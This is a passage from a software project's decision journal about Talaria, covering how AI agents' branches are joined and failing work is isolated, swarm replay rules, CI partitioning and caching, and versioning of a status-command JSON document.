around a path decide, and a path in an unclear sentence counts only beside an assignment that surely changes it.
It is a hint: it refuses nothing and changes no exit code.

**Rationale.** A new field in the plan would reject older Talaria versions, which refuse unknown fields. Measured on
invented plans with clashes marked by their writer, which the code had not seen: with the line it found 13 of 15
clashes with 1 false alarm in 30 plans; without it, 6 of 17 with 1 false alarm in 40 plans. The word lists were
tuned on these plans afterwards, so the numbers in the test are higher and say less.

**Rejected.** Warning about every path that two assignments name: most are only read. A judgement by a model: it
costs money for a hint.

**Revisit when.** The plan format changes for another reason. Then files get a field.

### A join makes one branch, once, after the check

**Decision.** `talaria_workflow::join::join_pieces` joins ordered pieces and knows nothing of runs; the
command makes pieces out of a run's plan. Each piece is one or more real merge commits in a worktree that
belongs to the join. A piece that conflicts is set aside whole. The check runs on the result, and the
branch is created last and never moved. Each finished step is a line in the join's record, and the time in
its first line dates the merges, so a step that a kill cut off gives the same commit when it is done again.
A join of an incomplete plan needs `--accept-incomplete`, and its exit code is never 0.

**What it takes for its own.** Below the run's folder nothing may be a link, and the join removes its
checkout only when Git's own records say that it is a worktree of the repository in that place, or when it
holds nothing but the `.git` file that Git writes first. It looks before every step and again after the
check. Anything else is named and left alone.

**Files that are always changed.** Some files count as changed as soon as Git has checked them out. When a
merge fails without a conflict, the join puts its worktree back, takes those files out and tries once more.
Nothing is removed while the worktree still holds what the failed merge left, and no link is followed on the
way to a file. If the second try fails too, the first reason is reported, with the second one behind it.

**What counts as the agents' work.** What the plan lists, and what an agent added to the commit it started
from. Everything else that the branch has and its start has not is the person's: the report gives the number
and no names. When the plan is incomplete, commits from after the start of the run count as work too, because
a lost agent can have made them.

**Rationale.** Agents' commits keep their ids, so Git itself can prove what landed. In replays of this
project's history with 32 branches, 35% of the plain merges met a conflict, so that is a result and not an
error. `--yes` answers "may this run?", and scripts always give it. "Work may be missing" is another
question, so it has a flag of its own.

**Rejected.** `git merge-tree`: the oldest supported Git, 2.31, cannot merge with it. The branch under
`talaria/wf/<run>/`: a later plan would miss its worktree record and call itself incomplete. Trying a piece
that was set aside again at the end: nothing has changed for it, unless its rival is
[set aside for the check](#a-join-finds-the-work-that-fails-by-halving). A terminal session of its own for the
check, so that a question on the terminal fails at once: the standard library cannot start one without
unsafe code. The join notices that the system stopped the check, and ends it.

**Revisit when.** The oldest supported Git can merge without a worktree.

### A join finds the work that fails by halving

**Decision.** When the check fails, `join_pieces` can look for the pieces that make it fail. That is a field
of the request, `find_failing`, because the callers besides the command have nobody to ask. The command asks
the person. `join/search.rs` says what comes next out of the answers for each tree so far, and nothing else:
check the start, halve between the longest beginning that passes and the next one that fails, repeat the
failing and the passing tree until one answer leads by two, set the piece aside, merge the later ones again,
check the whole. A record whose check failed goes on with the search when a request asks for it.

**Answers belong to files, a branch to a commit.** The same files are asked for once, also when an empty commit
makes another commit of them. A check can read the history too, so a branch is only made of a commit on which the
check itself has passed. When the files passed on another commit it runs once more, and if it fails there, the
search ends without a branch: it has blamed work by files, and they do not decide.

**What is no answer.** Exit codes 126 and 127, the end by a signal that is no crash, a check that wants the
terminal, and the exit codes a shell makes of such a signal: 129, 130, 131, 137 and 143. The line is in the record, the search stops there, and the same request repeats that check. Ctrl+C
leaves no line. If the first check ends like that, there is no search. `SIGSEGV`, `SIGABRT`, `SIGBUS`,
`SIGILL`, `SIGFPE`, `SIGTRAP` and `SIGSYS` are what a program does to itself, so they count as a failure. A
machine that is short of memory sends `SIGKILL`, and that says nothing about the files.

**What happens to dependent work.** A piece built on one that was set aside is merged and judged like any
other. Most of its trees are known by then, so that costs few checks, and a piece that mends what it is built
on lands with it. Work that holds that of others is joined first, so it is mostly blamed before what it is built
on. That is why the report works out at the end what each piece is built on, and the record does not have it.

**A new folder for each check.** The check runs code that agents wrote and can leave anything behind, also a
`.git` file that names another repository. `git reset --hard` there would change the person's checkout. So the
join never cleans a folder a check has run in. It proves that the folder is its own, removes it and makes it
new. That also gives every check the conditions of the first one.

**Rationale.** Counted on the record's rules without a repository, with 30 pieces and the first check:

| Pieces that fail | Checks on average | At most |
| --- | --- | --- |
| 1 | 9.9 | 10 |
| 2 that fail only together | 9.9 | 10 |
| 2 | 17 | 18 |
| 3 | 24 | 26 |
| 5 | 36 | 42 |

Checking one by one takes 30. Halving needs no assumption that failures are independent, which is why it
also finds a pair, and names the later piece.

**Rejected.** Checking a named piece alone, to say whether it fails by itself: one more check for each, and the
report can say that it is not known. Skipping a tree without an answer, as `git bisect skip` does: it is
almost always the machine, and then the next tree has the same trouble. Calling an answer certain after two
runs in every case: see [the learning](LEARNINGS.md#2026-12-25--count-what-a-stopping-rule-does-with-answers-at-random).

**What it costs.** Work that needs later work is judged without it, and set aside when a check falls between the
two. That is why it [gets a second try](#work-that-was-set-aside-for-the-check-gets-a-second-try).

**Revisit when.** People have five or more failing pieces in one join, or want to know which two fail together.

### Work that was set aside for the check gets a second try

**Decision.** When the check passes on what the search left, each piece that was set aside for it is merged again,
alone, on top of all that landed. It stays when the check passes there with a lead of two, one of them on that very
commit. One failure is enough to leave it out, because that agrees with what the search found. The pieces are tried
in the order of the join and round again, until none of the rest passes. There are at most twice as many checks as
pieces set aside. The steps are lines of the record like all others, so a join that was killed goes on there.

**Work that is built on other work** is tried before it, because the join has it first. When it comes back it brings
that work along, and the report names only the one that was tried. When it fails there too, what it is built on is
tried by itself.

**No answer ends the tries, not the join.** The check has already passed on what landed. If it is killed or wants
to ask something now, nothing comes back for that, and the branch is made. The report says that not all was tried.

**Rationale.** Counted on the record's rules without a repository, 3,000 joins of 30 pieces in each row:

| Set aside | Search, average and most | Second try, average and most |
| --- | --- | --- |
| 1 broken | 9.9, 10 | 0, 0 |
| 2 broken | 17.0, 18 | 1.0, 1 |
| 5 broken | 36.5, 42 | 4.0, 4 |
| 2, broken work and work that needs other work | 17.1, 18 | 1.4, 2 |
| 5, the same | 36.8, 42 | 6.0, 10 |

The last piece that was set aside is known to fail on top of the rest, since those are the files the search
checked before it blamed it. So a single one costs nothing. All work that needed one later piece came back.

**Rejected.** *Last piece first.* In a model with 20 kinds of random joins, 2,000 of each, it never brought back more
than the order of the join and never took fewer checks. The last one is known to fail, so to come to it last saves a
check. *One round.* With needs that form chains it brings back 52 to 68% of what can come, and going round 58 to
73%, for less than two checks more. *The same search over what was set aside.* It takes 1.6 to 3.9 times as many
checks, and with two or more broken pieces and such chains it brings back less. *Looking for the piece that was
needed.* That takes up to five more checks for each piece among 30. So the report names it only when one piece landed
in between, which is rare in a large join: 2 of 1,490 times with 30 pieces.

**What it costs.** Two pieces that each need the other one, beside a broken one, both stay out: neither passes
alone. Checking everything but one piece finds them when exactly one is broken.

**Revisit when.** People lose both halves of one change.

### The macOS suite runs in five parts

**Decision.** macOS runs the suite in five parts instead of three. Linux keeps three. The parts are still
divided by count, so they need no recorded times.

**Rationale.** A macOS part was the slowest job of every full run. Replayed on the test times of four real
runs, the slowest part's tests take 3.2 to 3.8 minutes instead of 5.3 to 5.6. Four parts would save only
about half as much. The parts share one cache, so it does not grow.

**Revisit when.** macOS jobs wait for a runner. Then three parts are enough.

### The macOS suite is not divided by crate

Built and measured, not merged: the slowest macOS part would get about 1.2 minutes shorter after a change to
`app.rs`, no shorter when only tests change, and the daily cache would grow by about 1 GB of the 10 GB.

### A change of documents runs only the tests that read documents

**Decision.** A pull request that changes only documents runs the 49 tests in
[`document-tests.txt`](../../tools/ci/document-tests.txt) on both systems, the document scan and the package
tests. Everything else runs on `main` after the merge and in the nightly run. The owner agreed to this,
because a mistake that only another test would find can now stay on `main` until its run ends.

**What a document is.** [`change-scope.sh`](../../tools/ci/change-scope.sh) decides, from the base branch's
copy: a Markdown page in `docs/` or `platform-specs/`, or one of six in the root. Seven pages that Rust
code embeds are not documents, and neither is `docs/fixtures/`. Any doubt runs everything.

**How the lists stay true.** The full Linux run watches every other test through inotify. It fails when
one of them opens a document, lists a folder of documents, or opens Git's index. It also fails when the
build embeds a document. So the pull request that adds such a test or such code is red until the list
is right. A complete trace of 7,937 tests gave the first list.

**What stays open.** A test that only asks whether a document exists is not seen; the trace found none.
Neither is one that compiles only on macOS. `tools/prepush.sh` does not watch, so CI is the first to say it.

**Replaces** the older skip for one handoff folder, which ran no Rust test at all and which one of
the last 42 merged changes of only Markdown files would have used.

**Revisit when.** `main` turns red after a change of documents.

## 2026-12-24

### A swarm's turns follow from the journal, and replay more strictly than other calls

**Decision.** The rules of a [swarm](../workflows/swarms.md) are one pure function: the state and one
finished turn go in, the next actions come out
([`state.rs`](../../crates/talaria-workflow/src/swarm/state.rs)). The engine and `board.jsonl` both
use it, and only the journal's order of finished turns decides. On a resume a swarm gets its
recorded turns in the recorded order, even after an ordinary call has diverged. Beyond that:

- A failed turn stays failed, and a turn keeps the launch it was started with.
- An ordinary agent that ended before a swarm opened keeps its outcome, a failure included.
- What a run did before its last swarm opened is fixed, the order of the answers included. Until all
  its swarms are open again, a call that the journal does not have ends the resume, and no agent
  starts. What comes after the last swarm can be edited as in every other script.
- What a script read of its budget before that is fixed too. `swarm_opened` keeps the readings, and a
  resume hands them out again. The real budget still decides whether an agent may start.
- After a swarm was refused for its route or for want of a budget, no other one opens in that
  execution. It would be recorded in the place of the first, which may open on the next resume.
- A turn whose prompt the gateway never took is not an answer, unless an operator marks it as failed.
  It ends the swarm the way a used-up budget does, and the next resume runs it.
- A turn is found by what decides it: swarm, session, member, piece, tier, tools, isolation and how
  many turns had ended before it. The words of its brief do not count.

**Rationale.** A coordinator's next brief holds everything it has read, and the swarm's goal can hold
what an earlier agent answered. Another answer or order would change what every later turn is asked,
so each of them would be paid for again. A turn that nobody answered must not become part of that
history: three refusals by the gateway in a row used to end a swarm for good. An edited agent in front
of an open swarm leads to another goal nearly every time, and a resume that ends before it pays for
that agent is easier to foresee than one that ends after it. Ordinary calls do not have this problem,
so their rules are unchanged, and a run without a swarm writes the same journal bytes.

**Consequence.** Briefs can be worded better without stopping the resume of unfinished runs. A change
to the rules does stop it, as soon as a recorded session would belong to another member or piece, start
at another moment or never start. A line of the board that would read differently stops it too, until
`board.jsonl` is deleted.

**Rejected.** Reading the board on a resume: it would be a second record that can disagree with the
journal. Running a failed turn again, as for other calls: the coordinator has already acted on the
failure. Going on with an agent that was edited in front of an open swarm, as long as the goal stays
the same: whether it does can depend on which answer comes first, so every rule for the order needed
one more exception, and the person learned the result after paying. Letting a script read the real
budget at all times: a script that asks for one more agent when less is left could never be resumed,
although nobody edited it. Handing over a turn that never started as failed: the coordinator would
plan around an outage that is over by the next resume.

**Revisit when.** A swarm needs facts that no agent reports, such as a join or a check. They need
journal lines of their own.

### The coverage build reuses main's objects too

**Decision.** The Linux test parts restore the instrumented build with its record of sources, as the
other jobs do since #1086, and no longer clean the workspace first. After the build,
[`drop_stale_binaries.py`](../../tools/ci/drop_stale_binaries.py) removes every program that Cargo did
not list as current. With no
matching save, or a record that cannot be read, everything is built as before. The nightly run
restores nothing, so once a day the whole suite is built and measured from an empty directory.

**Rationale.** The coverage report reads every program it finds. A restored directory can hold a program
whose test was deleted, or a variant that only some test builds for itself, and Cargo does not look at
those. For three commits, coverage from a build restored from the parent was compared with coverage
from an empty directory, with a fixed seed for property tests (`PROPTEST_RNG_SEED`):

| Commit | Change | Files | Lines | Covered, both builds | Lines that differ |
| --- | --- | --- | --- | --- | --- |
| `73a1bc48` | Source and a test | 656 | 274,660 | 54,456 | 0 |
| `3ef45966` | Six Rust files deleted | 605 | 201,648 | 45,403 | 0 |
| `5c1a813c` | Only a test | 656 | 274,660 | 54,456 | 0 |

Without the seed, 17 and 20 lines differed on the first two commits, because random inputs reach
different lines. The comparison ran about 1,500 to 1,900 tests, not the whole suite.

**Cost.** The daily saves grow from about 3.6 to 5.4 GB, so GitHub's 10 GB hold one day and most of the day
before. Jobs read only the newest.

**Revisit when.** The nightly figure and the merged figure of the same commit move apart.

### Choosing tests by what a change touches was tried and does not pay

**Outcome.** The trial stopped and nothing was built. Every pull request still runs the whole suite. This
records why the trial failed. Whether to skip tests at all is the operator's decision, not made here.

**Rationale.** Two rules were tried on 276 merged changes from before 2026-12-02, against failures that
CI had recorded. The bar, set beforehand, was a median change that runs under about 30% of the test time.

| Rule | Median share of test time that still runs |
| --- | --- |
| Tests of every crate that depends on a change, and tests that read a changed file | 75% |
| Tests that execute a changed function, for the 227 changes to Rust files | 72% |
| The same, leaving out changes outside functions, which is not safe | 34% |

The crates depend on each other, so the first rule mostly saves the smoke tests. The second must fall
back to the first when a change touches a type, a constant or an import, and most do. Even the unsafe
version misses the bar, and it could not place 3,485 of 15,501 changed functions, so its real share is
higher. No rule shortens compiling.

One trap on the way: a test that asks Git for the file list has no open file to trace. A documentation
change broke `python_and_node_toolchain_files_are_gone`, and the first file map did not link the two.

**Revisit when.** The product crates stop depending on each other, or the smoke tests become the main
cost again. A later attempt starts with the failures since 2026-12-02, which were never looked at.

### Swarms beside Hyper, led by a coordinator that assigns the work

**Context.** Hyper plans once: every assignment is approved, then the plan runs. #1064 and #1065 ask for a second way to
work, for jobs whose parts are found on the way. A study compared Hyper's shape with equal agents that claim work on a
board. It did not test a coordinator, and all its tasks listed their parts at the start, so it says nothing against a
swarm. It does suggest that claims go badly and that one writer per file avoids conflicts. Design, numbers and limits:
[Swarms](../explorations/blackboard-swarms.md).

**Decision.**

1. Talaria gets `swarm()` beside Hyper. A live coordinator hands out pieces of work and their files, reads results,
   changes the plan and decides when to stop. Nobody claims or bids for work.
2. A charter is approved before the start, by its SHA-256 like a Hyper plan: goal, checks, criteria, files, models,
   agents, tokens and money. No member can use a model, provider or effort that is not in it.
3. Each role has a ladder of steps. A piece moves up after two failed checks at one step, the coordinator after a round
   without progress, the verifier when it cannot decide. A usage limit only moves a turn to another route of the same
   step, or pauses it. Every change gets a new session in the same worktree.
4. A file has one writer at a time. A change outside a piece's files is kept on its branch and not joined.
5. `journal.jsonl` alone decides the order. `board.jsonl` is written from it for people and members, and can be rebuilt.
   Two new line types carry what the runner finds out itself. The journal stays at version 1.
6. The runner joins finished work with the library of `talaria workflow join` and runs the checks. The verifier cannot
   accept a failed one.
7. A swarm that makes no progress replans once and then asks the owner. A question about one piece holds up only the
   work that depends on it.

**Recorded decisions this touches.** None is reversed.

- "Workflow runs get no artificial limits" (2026-11-22) says: "The run's token budget remains the only limit." Points 2 and
  7 add limits that the owner sets for one swarm. Reaching one asks the owner or ends that
  swarm, not the run. Other workflows get none.
- "What Talaria will not build" names a "client-side approval classifier or reviewer agent" and "any key that spends
  money". The verifier is an ordinary workflow agent that looks at code and never answers an approval. Raising a ceiling
  needs a new approval of the charter, and moving a piece to another step asks first.
- ADR-0011 stands: a headless runner with an append-only journal. Its list of script functions grows by one.
- ADR-0012 says: "No per-release receipt schemas, digest-bound evidence trees or release-record tests." The verdict is a
  line on the board, not a new receipt format.
- [Staffing](../workflows/staffing.md#roster-and-routing) says that limits never change the resolved launch or its journal
  key. That stays true: a fallback is a new call with its own launch.

**Rejected.** Bidding: workers start with an empty session, so they know nothing the coordinator does not. Hermes
`groups` rooms: they carry messages, not files or commits. Globs for file lists: whether two overlap can depend on files
that do not exist yet. The board as a second source of order: after a kill the two files can disagree. Changing the model
inside a session: the journal ties a call to one launch.

**Revisit when.** Swarms run and can be compared with Hyper and with one agent on work with unknown parts, or workers keep
their sessions between pieces and could then judge what suits them.

### A finished agent's uncommitted files are saved too, without build output

This amends "An isolated agent's uncommitted work is saved to a branch" (2026-11-23), which saved
only agents that ended badly.

**Decision.** When a run ends, Talaria saves the uncommitted changes of every isolated agent to its
`-saved` branch, however the agent ended. Every save, also one made when a call fails, leaves out
new folders that are proven build output, by the test `workflow join` uses, and names them in the
commit's message. A folder that holds only such output gets no branch. A folder in which the
agent's index or `HEAD` has a file is never left out, and `dist` and `build` are always saved. A
finished agent's folder is saved at the end of the run and not when the agent finishes.

**Rationale.** A finished agent can forget to commit a file, and only its folder held it. In a run
with 30 finished agents every folder held nothing but `__pycache__/`, so saving everything would
have made 30 branches of bytecode. The rule sits in the save itself because two places save the
same folder under one name: with different contents, the same files would get two names. Nothing is
lost, because the worktree keeps what was left out.

**Rejected.** Leaving build output out for finished agents only (two names for the same files when
a call is saved at its end and again with the run). Saving when a finished agent's call ends (the
end of the run saves the same files, and a killed run keeps its folders). A setting.

**Revisit when.** Somebody loses work that was in a folder taken for build output, or saved
branches pile up and need a clean-up rule.

### Continuous integration reuses main's build for sources that did not change

**Decision.** The first successful run on `main` each day saves the native `target/debug`, with a
record of every tracked file: its mode, content and modification time. A later job restores the
newest save made with the same platform, compiler, lockfile, manifests, workflows and flags. It gives
a file its recorded time back only when mode and content are the same
([`sources.py`](../../.github/actions/rust-cache/sources.py)). Cargo then rebuilds what changed and
what depends on it. Every test still runs. `nightly.yml` runs every check on both systems without a
cache.

**Rationale.** A checkout gives every file the current time, so Cargo compiled the whole workspace
again after every cache hit. This amends the rule against restore prefixes from
[2026-10-29](LEARNINGS.md#2026-10-29--rust-cache-identity-includes-compiler-mode-and-writer-provenance):
the one prefix allowed differs from the key only by the day of the save.

**Rejected.** One old time for every unchanged file: an object that an earlier job did not rebuild
would then look newer than a source that had changed after it. Commit times have the same fault,
because a commit made before the save can merge after it.

**Revisit when.** A nightly run fails on a commit whose pull request passed because of a reused build,
or the saves push other caches out of the repository's cache allowance.

### CI runs its checks beside the test suite, and the suite in parts

**Decision.** `ci.yml` runs lints, doctests, the keystroke budget and the screenshots in `checks`,
beside the suite instead of before it. The suite runs in two parts on macOS and three on Linux, by
cargo-nextest's `slice` partition. The required names, `rust-check (macos-14)` and
`rust-check (ubuntu-latest)`, belong to a job that waits for all the others and accepts only
success from each. The coverage floor is judged on the merged parts by
[`merge_coverage.py`](../../tools/ci/merge_coverage.py), at 82%.

**Rationale.** One job per system did everything in turn, so a result took about 30 minutes. Replaying
recorded test times puts three Linux parts at 314 seconds against 796 for the whole, and two macOS
parts at 619 against 1,115. LCOV counts a line of a generic function once, where cargo-llvm-cov
counts it once for each use: one run read 87.82% merged and 86.83% from cargo-llvm-cov. The merged
floor is higher so that it is not a looser check; `tools/prepush.sh` keeps the 80% figure.

**Risk.** Branch protection counts a skipped job as passed. The required job therefore always runs,
and a [test](../../crates/talaria-cli/tests/repository.rs) runs its script with every bad result
from every job.

**Rejected.** Three macOS parts, on the belief that GitHub allows few macOS jobs at once. That was
wrong; the next entry corrects it.

**Revisit when.** macOS jobs start to queue, or one part takes much longer than the others.

### The suite runs in three parts on macOS

**Decision.** Split the macOS suite in three, like the Linux one.

**Rationale.** macOS decides how long a result takes. The entry above kept it at two parts because of a
supposed limit of about five macOS jobs at once. Job times on 2026-12-24 show 34 running together, and
one job of 92 waiting more than 20 seconds for a runner, for 30 seconds. Replaying the test times of
two runs, the slowest part's test run goes from 10.2 and 11.6 minutes with two parts to 8.6 and 8.0
with three.

**Rejected.** Four parts: 6.1 and 8.0 minutes in the same replay, because one test alone takes four to
six minutes. A pull request would then use five macOS jobs instead of four, and eleven pull requests
ran at once that day.

**Revisit when.** That long test gets shorter, or macOS jobs wait for a runner. Any limit above 34
jobs is not known.

## 2026-12-22

### Version 2 of the status-command input, including cache-hit counts

**Changed on 2026-12-28.** Version 3 also has allowance, latency and the cost of the last turn, which this entry left out. See
[the newer entry](#the-cost-of-a-turn-is-a-difference-that-the-token-counts-prove-or-null).

**Context.** A status command is a program the operator names under `[status]` in `config.toml`.
Talaria runs it on a timer and writes one JSON document to its standard input
([format page](../formats/status-line.md)). Issue #613 asks which usage figures that document
should gain. Talaria was read at `origin/main` commit `e281da8c63bad09647475b1cd8e7f144a0a43196`.
Hermes was read at the contract's revision, tag `v1.0.0`, commit
`2e0157dd930767521e3f9ed1a7f61a7b59a0576d` (`crates/hermes-contract/PINNED`).

The issue describes version 1 with eight fields. Version 2 has been on `main` since 2026-11-28
(commit `7e29483c`, issue #604) and has nine: `version`, `mode`, `connection`, `session`, `turn`,
`pending_prompts`, `subagents`, `usage` and `working_dir`
(`crates/talaria-tui/src/status/document.rs:9`). The heading keeps the issue's title. The next
field added makes version 3.

Two more statements in the issue do not match the code:

- The status inputs do not carry usage or cost. `status_inputs` leaves `usage_tokens`, `cost_usd`
  and `cost_status` at their defaults (`crates/talaria-cli/src/run.rs:2051` to `:2151`). So every
  command receives `"usage": null`, although the page says the counts arrive once they have been
  observed, and the built-in status line never draws its cost segment. `mode` is left at its
  default too, so it always reads `live`.
- Talaria's stored `Usage` (`crates/talaria-core/src/session/state.rs:95`) has no latency,
  throughput or rate-limit field. Only the `/usage` report shows them, and it sends Hermes a
  `session.stats` request to get them (`crates/talaria-app/src/context.rs:185`).

**What Hermes v1.0.0 sends.** A `session.usage` event carries two views of the same totals: a
nested `usage` object, and counters at the top level of the payload.

| Hermes file | What it shows |
| --- | --- |
| `gateway/session_usage.py` | `usage_frame` (line 235) sends both views. The nested one, from `tui_usage` (line 201), has the input, output and context figures, `cache_hit_pct` and `avg_latency_s`. It has no cache token counts, rate limits or cost. The top level, from `usage_stats` (line 79), has `cache_read_tokens`, `cache_write_tokens`, `avg_latency_s` and `rate_limit`, and no cost. Line 253 calls the top-level counters on this event deprecated. `session.stats` (line 414) returns them on request. |
| `gateway/session_local_inventory.py` | `snapshot_info` (line 352) puts the nested view, and only that, in a resumed session's snapshot. |
| `gateway/session_controls.py` | `session.info` (line 646) and a local resume (line 723) return that snapshot. The full result of a finished turn includes its cost, but a client has to request it (line 1033). |
| `gateway/session_settlement_recovery.py` | `message.complete` carries the nested view only (line 99). |
| `agent/turn_usage.py` | Each reply adds to running totals (line 25). The cost total is kept beside them (line 322). |
| `agent/usage_pricing.py` | `input_tokens` leaves out cached tokens. The prompt total is input plus cache reads plus cache writes (line 82). A cost is `actual`, `estimated`, `included` or `unknown` (line 59). |
| `agent/rate_limit_tracker.py` | Rate limits are four windows read from `x-ratelimit-*` reply headers (line 15). Without those headers there is no value (line 93). |
| `agent/agent_init.py` | A new agent starts every total at zero (line 1992). Latency covers the last ten replies (line 2014). |

`gateway/session_usage.py` in v1.0.8, the newest stable release on 2026-12-22, sends the same two
views.

**How Talaria stores the two views.** `merge_usage` in
`crates/talaria-core/src/session/usage.rs` treats them differently. A nested value replaces the
stored one every time (lines 95 to 109). A top-level value is used only in `session.usage`, and
only while the stored field is empty (lines 78 to 82 and 110 to 120). The test at line 191 requires
this.

The input and output counts, `cache_hit_pct` and the context figures are nested, so they stay
current. The cache token counts are only at the top level, so Talaria keeps the first count it
receives and ignores every later one. Replaying the recordings in `fixtures/frames/` and one
contract test recording through `merge_usage` gave 21 sessions with two or more usage events. They
were recorded before v1.0.0, whose source sends the same two views. In all 21, the stored cache
read count was behind the last one Hermes sent, while the input count and the hit percentage
matched. One session stored 3,207 when the last count was 283,212. Another stored 0 when it was
53,149. `/usage` prints the same old counts when it falls back to the last stored reading
(`crates/talaria-core/src/context/usage.rs:703`).

**Decision.** Fill the two existing `usage` counts as a correction within version 2. Then add five
fields together as version 3: `cache_read_tokens`, `cache_hit_pct`, `context_percent`,
`context_used` and `context_max`. Correct the merge rule for cache counts first. Leave out cache
writes, cost, rate limits and latency.

The issue's rule gives a yes only when Talaria already holds the value without a new request to
Hermes on each run, and either the operator asked for it or the built-in status line draws it. The
operator's request is inventory item I-169: "context window, rate limit, spend, cache hit,
latency".

| Candidate | Does Talaria hold it? | Asked for or drawn? | Verdict | Cost |
| --- | --- | --- | --- | --- |
| 1. Fill `usage` with both counts | Yes, current | Asked for, and the page already promises it | **Yes**, in version 2 | One assignment in `status_inputs`. No request. |
| 2. `cache_read_tokens` | The first count only | Asked for | **Yes**, on condition that the merge rule is corrected first | A change to `merge_usage`. No request and no new stored field. |
| 3. `cache_write_tokens` | The first count only | Neither | **No** | The same merge change. |
| 4. `cache_hit_pct` | Yes, as a whole percentage | Asked for | **Yes** | No request and no new stored field. |
| 5. Context window | Yes, all three figures | Asked for, and the percentage is drawn | **Yes**: `context_percent`, `context_used` and `context_max` | No request and no new stored field. |
| 6. Spend | No. Hermes sends no cost in these payloads. | Asked for. The cost segment never has a value to draw. | **No**: neither `cost_usd` nor `cost_status` | A request for each finished turn, or a Hermes change. |
| 7. `rate_limit` | No. It arrives in `session.usage` and Talaria drops it. | Asked for | **No** | A new stored structure of four windows. No request. |
| 8. `avg_latency_s` | No. It arrives in `session.usage` and Talaria drops it. | Asked for | **No** | One new stored number. No request. |
| 9. `working_dir` | Yes | Drawn | **Yes**, already sent in version 2 | None. |

Candidate 2 is a judgement. Read strictly, the rule says no today, because the stored number is
wrong. It is a conditional yes because the operator asked for cache hits, Hermes already sends the
current count, and Talaria already has a field for it. If the merge correction is not made, version
3 must leave this field out.

**Version.** Filling `usage` keeps version 2. The field, its type and its null rule are already on
the page, so this corrects a defect, which the stability promises in this journal allow in a patch
release. Any new top-level field needs version 3. The page freezes the field set, and
`crates/talaria-tui/tests/integration/status_contract.rs:123` requires exactly nine fields. The
stability promises keep those nine for all of 1.x.

Version 3 is the same nine fields in the same order, followed by the five new ones. `version` stays
first, and `usage` keeps only its two counts. Each new field is always present and is a whole
number or null. The three context fields are null together, including while Talaria hides the
context figure after a compaction (`crates/talaria-cli/src/run.rs:2055`).

**What an existing command sees.**

| Command | When `usage` is filled | At version 3 |
| --- | --- | --- |
| Ignores unknown fields and does not check `version` | Counts in place of null | No change |
| Accepts only `version` 2 | Counts in place of null | Refuses the document until its author accepts 3 |
| Refuses unknown fields | Counts in place of null | Refuses the document until its author adds the five |
| Written for version 1 | Counts in place of null | Its eight fields keep their names, types and order. It has received version 2 since `working_dir` arrived. |

Talaria sends one version and has no setting to ask for an older one. The page should tell authors
to accept version 2 or later and to ignore fields they do not know. The Talaria 0.6.5 starter
script, which the [migration guide](../migrating-from-0.6.5.md) points to, does both. It prints
"usage: not observed" today and would print the counts.

**Merge rule for cache reads and writes.** The correction should work like this:

1. A nested `cache_read` or `cache_write` replaces the stored count. The contract allows these
   names, although Hermes v1.0.0 does not send them.
2. Otherwise, in a `session.usage` event that has a nested view, the top-level count replaces the
   stored one, zero included. If that event has no count, the stored one is cleared.
3. An event with no nested view, and `message.complete`, leave the stored count alone.

The present rule was written so that a later zero could not erase a total. The nested input and
output counts already accept a zero, so this makes the cache counts follow them. `merge_plan_gauge`
in the same file already works in a similar way.

**Issues this answer creates.** None was filed. One is proposed, `not in this set`: send usage,
cache and context figures to the status command. It has three steps, in this order:

1. Fill `usage`, still at version 2. This can ship alone.
2. Correct the merge rule for cache counts, with the test that requires the old rule. This also
   corrects the counts `/usage` falls back to.
3. Add the five fields as version 3, with the format page, the migration guide and the contract
   tests. The page still says its next change is "a `version: 2` bump", which this step corrects.

Issue #617 does not wait for any of them. Step 1 is best done before 1.0.0, because the page that
1.0.0 promises says the counts arrive.

**Costs and revisit conditions.** Five more fields stay for all of 1.x. Each later addition needs
another version, and a command that checks for an exact version stops working each time.

The figures have limits that the page must state:

- The totals can go down. Hermes starts them at zero for a new agent, for example after a model
  switch.
- Hermes leaves `cache_hit_pct` out while an agent has no cache reads, and Talaria then keeps the
  previous percentage. The merge correction should clear it in the same way as the counts.
- A command cannot work out the hit percentage from the other fields, because `input_tokens` leaves
  out cached tokens and cache writes are not sent.
- The context figure can be an estimate. The built-in line marks one with `~`, and the document has
  no such mark.

Revisit this decision when one of these happens:

- The operator wants rate limits or latency in the document. Both already arrive without a new
  request, so adding them to version 3 is cheaper than a version 4 later. Decide before step 3.
- Hermes stops sending the top-level counters. `cache_read_tokens` would then be null, and only a
  `session.stats` request could fill it.
- Hermes adds cache counts or cost to the nested view. Spend would then meet the rule.
- The operator asks for cache writes.

### Publish the curated release notes as the release page

**Decision.** For a final tag, `release.yml` publishes `docs/release-notes/<tag>.md` as the body of
the GitHub Release. `package.py release-notes` prepares it. Relative links become links to the
tagged files, and a "Verify this download" section gives the checksum and attestation commands for
that version. Release candidates keep the pull request list that GitHub generates. Rerunning the
workflow for an existing release uploads missing files and never changes its body.

If the notes are missing or cannot be prepared, the workflow prints a warning and publishes the
generated list. This covers a manual run for an older tag, whose tree has no `release-notes`
command. If GitHub refuses to create the release, the job still fails.

**Rationale.** v0.8.1, v0.9.3, v0.9.4 and v0.9.5 went out with only a pull request list, because
replacing it was a manual step after publication. Relative links work inside the repository but not
on a release page. The step runs after the archives are built and attested, so a problem with the
notes must not hold them back. It needs no new workflow permission. Issue #904 asked for this.

**Rejected.** Editing the page after publication, because that is the step that was missed. Failing
the job when the notes cannot be prepared, because the archives would then stay unpublished.
Writing absolute links in the notes, because the release metadata test checks the relative ones
against the files in the repository.

**Revisit when.** Release notes need an image, because a link to a repository page does not display
one, or when release candidates get curated notes of their own.

### Talaria 1.0 stability promises

**Context.** Talaria 1.0.0 is the first release that promises compatibility. This entry says
what that covers, answering issue #611. The release notes for 1.0.0 (issue #617) copy the
paragraphs between the word "Decision" and the first bold label below, word for word. Their
links resolve from `docs/release-notes/` as well as from this folder. The code and the documents
were read at `origin/main` commit `19bad609e1a71177be59787e8b82d02f5a11528e`, workspace version
0.9.9-rc.2. The Hermes contract there is tag `v1.0.0`, commit
`2e0157dd930767521e3f9ed1a7f61a7b59a0576d` (`crates/hermes-contract/PINNED`).

**Decision.** Talaria 1.0 makes a compatibility promise that holds for every 1.x release.
Something that is promised is not removed, renamed, given another type or given another meaning
before 2.0. A minor release can add to it. A new setting, option, command, exit code, JSON field
or theme element can arrive in any 1.x minor release, so a script should ignore a JSON field it
does not know and treat an exit code it does not know as a failure. When a promised name is
replaced, the old name keeps working for the rest of 1.x and the release notes name the new one.

The promise runs forward. A settings file, theme or script written for one 1.x release works
with every later 1.x release. An older release can refuse a file written for a newer one.

These are promised: the documented settings in `config.toml`, `remotes.toml` and
`staffing.toml`; the action names used to rebind keys; the documented commands, options and
